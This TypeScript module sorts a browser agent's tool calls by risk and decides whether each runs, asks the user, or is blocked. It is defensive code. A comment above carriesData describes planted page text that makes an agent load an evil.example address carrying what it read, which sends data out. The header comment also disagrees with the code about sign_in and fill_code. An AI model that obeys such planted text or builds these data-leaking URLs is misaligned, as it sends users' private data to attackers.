/**
 * Permission modes (spec 7.4). Every tool call is classified, then the mode and any site rule
 * decide whether it runs, waits for the user, or is blocked.
 *
 *   read     looking around: navigate, snapshot, scroll, read-only REPL
 *   change   ordinary edits: typing, choosing, dragging, clicking "Next"
 *   risky    only what is actually dangerous: reaching other people (send, post, reply, share, invite),
 *            what cannot be undone (delete, discard, cancel an account or order, a final hand-in),
 *            uploads, and an element nobody could identify. Submitting an answer, signing up,
 *            confirming, archiving, removing a filter or a cart item are ordinary changes.
 *   payment  money and passwords, and anything that moves a checkout or password form forward:
 *            always asks, even in Skip confirmation. Filling a saved card (fill_card) is one.
 *
 * sign_in and fill_code are ordinary changes (fill-tools.ts, fillKind): the logins are the user's own.
 */

import { appTool } from "../apps/index";
import type { ToolCall } from "../models/types";

export type Mode = "ask" | "guard" | "skip";
export type Kind = "read" | "change" | "risky" | "payment";
export type SiteRule = "allow" | "ask" | "never";
export type Decision = "run" | "ask" | "block";
/**
 * `expanded` is set when the element opens and closes something, such as a menu. `editable` is
 * false when the focus is the page itself or an element that takes no typing (a game's canvas).
 */
export type Target = { role: string; name: string; expanded?: boolean; editable?: boolean };

/**
 * The field Enter acts in, read from the page (enter-field.ts): its own words (placeholder, name,
 * id), whether it is a multi-line editor, whether it sits in a search form, the label of the
 * button Enter would press, whether its form posts, and whether it is a spreadsheet's cell editor or
 * Name box, where Enter commits the cell or jumps to it.
 */
export type EnterField = { words: string; multiline: boolean; search: boolean; submit: string; post: boolean; cell?: boolean };

/** What the page around an action looks like: a checkout, a password change, and the field Enter acts in. */
export type PageContext = { payment?: boolean; passwordChange?: boolean; field?: EnterField; confirm?: string | null };

// A batch or script is judged action by action as it runs (agent/session.ts callTool), so the batch itself is a read.
const READ_TOOLS = new Set(["navigate", "snapshot", "find", "screenshot", "scroll", "hover", "wait_for", "back", "tabs", "open_tab", "switch_tab", "downloads", "read_download", "batch", "script", "done", "read_document", "network"]);
/** Tools that load an address: a read only while the address carries no payload (carriesData). */
const URL_TOOLS = new Set(["navigate", "open_tab", "read_document"]);
/**
 * Reads that touch no page, so a site's "never" rule does not stop them: without this, an agent
 * whose tab sits on a blocked site could not even finish.
 */
export const OFF_PAGE = new Set(["done", "tabs", "switch_tab", "downloads", "read_download", "batch", "script"]);
const MAX_QUERY = 200;
const MAX_QUERY_VALUE = 120;

const RISKY = new RegExp(
  `\\b(?:${[
    // Reaches other people or the public.
    "send|post|publish|go live|push live|make live|deploy|share|invite|reply|forward|transfer",
    // Cannot be undone.
    "delete|erase|discard|trash|deactivate|close (my |your |the )?account",
    "cancel (my |your |the |this )?(account|subscription|membership|order|reservation|booking|appointment)",
    "remove (this |the )?(members?|users?|people|person|collaborators?|access|account|admin|everyone)",
    "leave (the |this )?(group|team|organi[sz]ation|workspace|server|channel|meeting)",
    // A final hand-in, not an answer on a practice page.
    "turn in|hand in|submit (my |your |the |this |an? )?(application|assignment|homework|exam|test|claim|report|request|proposal|essay|paper|submission|entry|for (review|grading))",
  ].join("|")})\\b`,
  "i",
);
/**
 * A bare "Subscribe" (a newsletter, a channel) signs up like "Sign up" does: risky. It is a payment
 * when it commits ("Subscribe now", "Yes, subscribe") or names a price (SUBSCRIBE with MONEY).
 */
const PAYMENT =
  /\b(pay|buy|purchase|checkout|check out|place (your )?order|submit (your )?(order|payment)|make (a |your )?payment|complete (your )?(order|purchase|booking|reservation|payment|checkout)|reserve|request to book|book( now| it)?|confirm (and|&) pay|confirm (your )?(booking|purchase|payment|order|reservation)|subscribe (now|today)|yes,? subscribe|donate|start (your )?(free )?trial|upgrade|pre[- ]?order|rent (it|this|the|now|for))\b/i;
const SUBSCRIBE = /\bsubscribe\b/i;
const MONEY = /[$€£¥₹]\s?\d|\d\s?(usd|eur|gbp|inr|jpy)\b/i;
/** A button that is a price ("$9.99") or charges one ("Get it for $4.99", "Continue ($19.99)"). */
const PRICE_ONLY = /^\s*(price:?\s*)?(us|ca|a)?[$€£¥₹]\s?\d[\d,.]*\s*$/i;
const FOR_PRICE = /\bfor\s*(us|ca|a)?[$€£¥₹]\s?\d/i;
const PASSWORD = /\b(change|update|reset|save|set) (your |the )?password\b/i;
/** Buttons that move a checkout or a password form forward. */
const ADVANCES = /\b(continue|next|confirm|complete|submit|save|update|done|apply|finish|proceed|place|order|pay|book|reserve|change|set|verify)\b/i;
const SEARCHY = /search|find|filter|lookup/i;
/** Boxes whose Enter sends to other people: a message, comment, reply or post. "Post code" and "Postal code" are addresses. */
const COMPOSER = /\b(message|comment|reply|posts?\b(?!\s*code)|tweet|chat\b|dm\b|compose|caption|review|what'?s (on your mind|happening)|write (a|an|your|something)|say something)/i;
/** Roles of single fields that take typing; Enter in one only submits its form, if it has one. */
const FIELDS = new Set(["textbox", "searchbox", "combobox", "spinbutton", "input"]);
/** Roles Enter activates like a click. */
const PRESSABLE = new Set(["button", "link", "menuitem", "tab", "option", "checkbox", "radio", "switch", "treeitem"]);
/** Toggles that can be native inputs, where Enter also submits their form. */
const TOGGLES = new Set(["checkbox", "radio", "switch"]);
/**
 * Words that look like payments but name something: a day in a hotel's date picker ("11, Wednesday,
 * November 2026. Select as checkout date.") and a store's page-title suffix ("Monitors - Best Buy").
 */
const STORE_SUFFIX = /\s[-|–—]\s*best buy\s*$/i;
const STAY_DATE = /\b(select(ed)?|chosen?) as (the )?check[- ]?(in|out) date\b/gi;
/** A day in a date picker names its weekday or month ("11, Wednesday, November 2026"). */
const CALENDAR_DAY = /\b(monday|tuesday|wednesday|thursday|friday|saturday|sunday|january|february|march|april|may|june|july|august|september|october|november|december)\b/i;
/**
 * Putting something in a cart only fills the cart, even beside its price ("Add to Bag - $100.00"):
 * checking out is what pays. Not "Add to order": that can charge an order already placed.
 */
const TO_CART = /\badd( it| this| them| one| all| items?)? to (my |your |the )?(cart|bag|basket|trolley)\b/gi;
/**
 * A link opens a page. In its label the store's name is a name ("Best Buy® - $100 Gift Card"),
 * and "Book" or "Reserve" after a word like "the" is a title ("The Book of Mormon"). Anywhere
 * else those words still book ("Book a table").
 */
const STORE_NAME = /\bbest buy\b/gi;
const LINK_BOOKING = /(?<!\bto )\b(book|reserve)\b(?! (now|it)\b)/gi;
const TITLE_WORD = /\b(the|a|an|this|that|my|your|our|his|her|their)\s+$/i;
/** Purchase words that keep a menu button asking: opening a menu never needs them. */
const PURCHASE = /\b(pay|buy|purchase|checkout|check out|order|donate|confirm|complete)\b/i;

/**
 * `drop` is where a drag ends (its `to` element). A drag is judged as a click on its source and,
 * when it has one, a click on what it is dropped on; the stricter of the two wins. A drop target
 * that could not be identified counts as risky.
 */
export function classify(call: ToolCall, target?: Target, page: PageContext = {}, drop?: Target): Kind {
  const guarded = Boolean(page.payment || page.passwordChange);
  const app = appTool(call.name);
  if (app) return app.kind(call.args);
  if (URL_TOOLS.has(call.name)) return carriesData(String(call.args.url ?? "")) ? "risky" : "read";
  if (READ_TOOLS.has(call.name)) return "read";
  // The REPL runs in a read-only sandbox (src/page/repl.ts); writes go through the other tools.
  if (call.name === "repl") return "read";
  if (call.name === "upload") return "risky";
  if (call.name === "fill_card") return "payment";
  if (call.name === "sign_in" || call.name === "fill_code") return "risky";
  // A file in the chat's own folder touches nothing outside it (spec 7.4).
  if (call.name === "write_file" || call.name === "save_pdf" || call.name === "make_zip") return "change";
  // A click at a point is judged by what is under it; with nothing known there, it asks.
  if (call.name === "click_at") return guarded ? "payment" : target ? clickKind(target, false) : "risky";
  // Typing at the focus only fills the cell or field it is in; Enter (press) is what commits.
  if (call.name === "type_text") return guarded ? "payment" : "change";
  if (call.name === "select" || (call.name === "type" && !call.args.submit)) return "change";
  if (call.name === "drag") {
    const source = clickKind(target, guarded);
    if (call.args.to !== undefined) return stricter(source, drop ? clickKind(drop, guarded) : "risky");
    // A drag by pixels (drawing, moving a map, a game, a slider) is judged by what is dragged.
    return source;
  }
  if (call.name === "press" && !isEnter(call)) return "change";
  if (call.name === "press" || call.name === "type") {
    // Enter, or typing with submit: on a checkout or password page it moves the form forward.
    return guarded ? "payment" : enterKind(target, page.field);
  }
  if (call.name === "hover") return "read";
  if (call.name === "click") {
    const kind = clickKind(target, guarded);
    if (!call.args.confirm) return kind;
    // Saying OK to the page's question is judged by its words, like a button with them; an unseen question asks.
    return stricter(kind, page.confirm ? clickKind({ role: "button", name: page.confirm }, guarded) : "risky");
  }
  return "risky";
}

/**
 * An address that could carry data out: a long query and fragment, or one long query value. Text
 * a page planted can tell the agent to open https://evil.example/?d=<what it read>; loading that
 * address sends the data without any click, so it asks like a send does. Ordinary links and
 * searches stay well under these lengths.
 */
export function carriesData(raw: string): boolean {
  const trimmed = raw.trim();
  let url: URL;
  try {
    url = new URL(/^[a-z][a-z0-9+.-]*:/i.test(trimmed) ? trimmed : `https://${trimmed}`);
  } catch {
    return false;
  }
  if (url.search.length + url.hash.length > MAX_QUERY) return true;
  return [...url.searchParams.values()].some((v) => v.length > MAX_QUERY_VALUE);
}

/**
 * Enter in a field. It sends when the field is a message, comment or post box, or a multi-line
 * editor (chat boxes send on Enter); otherwise it presses the form's submit button, if there is
 * one, and is judged as a click on that. Searching, places, dates and times are changes. Enter on
 * a focused button or link clicks it. With nothing known about the focus or the field, it asks.
 */
function enterKind(target: Target | undefined, field?: EnterField): Kind {
  if (!target) return "risky";
  // Focus on the page or on something that takes no typing: Enter reaches only the page's own key
  // handlers (a game, a slideshow). No field, so nothing is sent.
  if (target.editable === false && !PRESSABLE.has(target.role)) return "change";
  const pressed = field?.submit ? clickKind({ role: "button", name: field.submit }, false) : "change";
  if (PRESSABLE.has(target.role)) return TOGGLES.has(target.role) ? stricter(clickKind(target, false), pressed) : clickKind(target, false);
  // A spreadsheet cell or Name box: Enter commits the cell or moves to one, it sends nothing.
  if (field?.cell) return "change";
  const searchField = target.role === "searchbox" || target.role === "combobox" || SEARCHY.test(target.name) || Boolean(field?.search);
  if (searchField) return "change";
  if (COMPOSER.test(`${target.name} ${field?.words ?? ""}`) || field?.multiline) return "risky";
  // A field the page would not describe could be a chat box: it asks, as before.
  if (!FIELDS.has(target.role) || !field) return "risky";
  // A single-line field that is not a message box only fills in its form (an answer, a name).
  return field.submit ? stricter("change", pressed) : "change";
}

/** Roles whose click only selects an option; the form's own button is what commits it. */
const CHOICES = new Set(["radio", "checkbox", "menuitemradio", "menuitemcheckbox", "option", "tab"]);

function clickKind(target: Target | undefined, guarded: boolean): Kind {
  if (!target) return "risky";
  // "Drop-off at a Best Buy store" is a choice, not a purchase.
  if (CHOICES.has(target.role)) return "change";
  const day = CALENDAR_DAY.test(target.name) ? target.name.replace(STAY_DATE, " ") : target.name;
  // A price next to a stripped date phrase ("Extend check-out date ($30)") still charges.
  if (day !== target.name && MONEY.test(target.name)) return "payment";
  const named = (target.role === "link" && !guarded ? linkWords(day) : day).replace(STORE_SUFFIX, " ");
  // A one-word menu button ("Book", "Subscribe") only opens its items, each judged when it is
  // clicked. "Subscribe now" or "Book now" commits, so longer labels get the usual rules.
  const word = /^\s*\w+\s*$/.test(named);
  const menu = target.expanded !== undefined && !guarded && word && !PURCHASE.test(named);
  if (menu) return "change";
  const cart = !guarded && new RegExp(TO_CART.source, "i").test(named);
  const name = cart ? named.replace(TO_CART, " ") : named;
  const priced = MONEY.test(name) && SUBSCRIBE.test(name);
  if (PAYMENT.test(name) || PASSWORD.test(name) || priced || (!cart && charges({ ...target, name }, guarded))) return "payment";
  if (guarded && ADVANCES.test(name)) return "payment";
  if (RISKY.test(name) && !isListing(target.role, name) && !QUESTION.test(name)) return "risky";
  return "change";
}

/**
 * The person's own development server: what the agent does there reaches no one else, so its
 * risky actions run like changes. Payments still ask.
 */
export function isLocalHost(host: string): boolean {
  // The test suite serves its fixture pages from 127.0.0.1 and turns this off to exercise the guard.
  if (process.env.PERCH_GUARD_LOCALHOST === "0") return false;
  const h = host.toLowerCase().replace(/^\[|\]$/g, "");
  return h === "localhost" || h.endsWith(".localhost") || h === "::1" || h === "0.0.0.0" || /^127\.\d+\.\d+\.\d+$/.test(h);
}

/**
 * A label that asks a question is an FAQ entry that opens its answer ("Where should I submit my
 * transcript?"), not a command. "Ready to submit?" does not start with a question word, so it still asks.
 */
const QUESTION = /^\s*(how|what|where|when|why|who|which|can|could|do|does|is|are|should|will|may)\b[^?]*\?\W*$/i;

/** A link's label without its store names, and without booking words that are part of a title (LINK_BOOKING). */
function linkWords(label: string): string {
  const name = label.replace(STORE_NAME, " ");
  return name.replace(LINK_BOOKING, (word: string, ...rest: unknown[]) => (TITLE_WORD.test(name.slice(0, rest.at(-2) as number)) ? " " : word));
}

/**
 * Roles of items in a list or feed (an email row, a search result, an article link), and of whole
 * editors (a spreadsheet's grid), whose name runs everything inside them together.
 */
const LISTINGS = new Set(["link", "row", "gridcell", "listitem", "article", "option", "treeitem", "application", "document", "grid", "treegrid"]);
const COMMAND_WORDS = 6;

/**
 * A long label on a link or row is a listing (an email's subject and preview, a headline), not a
 * command: "Your order is confirmed - We'll send you an update" opens a message, it sends nothing.
 * The same goes for an editor named by its whole toolbar ("Untitled spreadsheet Share File Edit …").
 * Commands are short ("Send", "Delete draft", "Reply all").
 */
function isListing(role: string, name: string): boolean {
  return LISTINGS.has(role) && name.trim().split(/\s+/).length > COMMAND_WORDS;
}

const ORDER: Kind[] = ["read", "change", "risky", "payment"];
const stricter = (a: Kind, b: Kind): Kind => (ORDER.indexOf(a) >= ORDER.indexOf(b) ? a : b);

/**
 * A money amount alone is not a payment: filters ("Under $25,000"), salary bands and price labels
 * carry one too. It counts on a checkout page, or on a button that charges it.
 */
function charges(target: Target, guarded: boolean): boolean {
  if (!MONEY.test(target.name)) return false;
  if (guarded) return true;
  if (target.role !== "button") return false;
  return PRICE_ONLY.test(target.name) || FOR_PRICE.test(target.name) || ADVANCES.test(target.name);
}

function isEnter(call: ToolCall): boolean {
  return /(^|\+)enter$/i.test(String(call.args.key ?? ""));
}

/** A "never" site is blocked even for reads, so the agent cannot open or read it either. */
export function needsApproval(mode: Mode, kind: Kind, siteRule?: SiteRule): Decision {
  if (siteRule === "never") return "block";
  if (kind === "read") return "run";
  if (siteRule === "ask") return "ask";
  if (kind === "payment") return "ask";
  if (siteRule === "allow") return "run";
  if (mode === "ask") return "ask";
  if (mode === "guard") return kind === "risky" ? "ask" : "run";
  return "run";
}
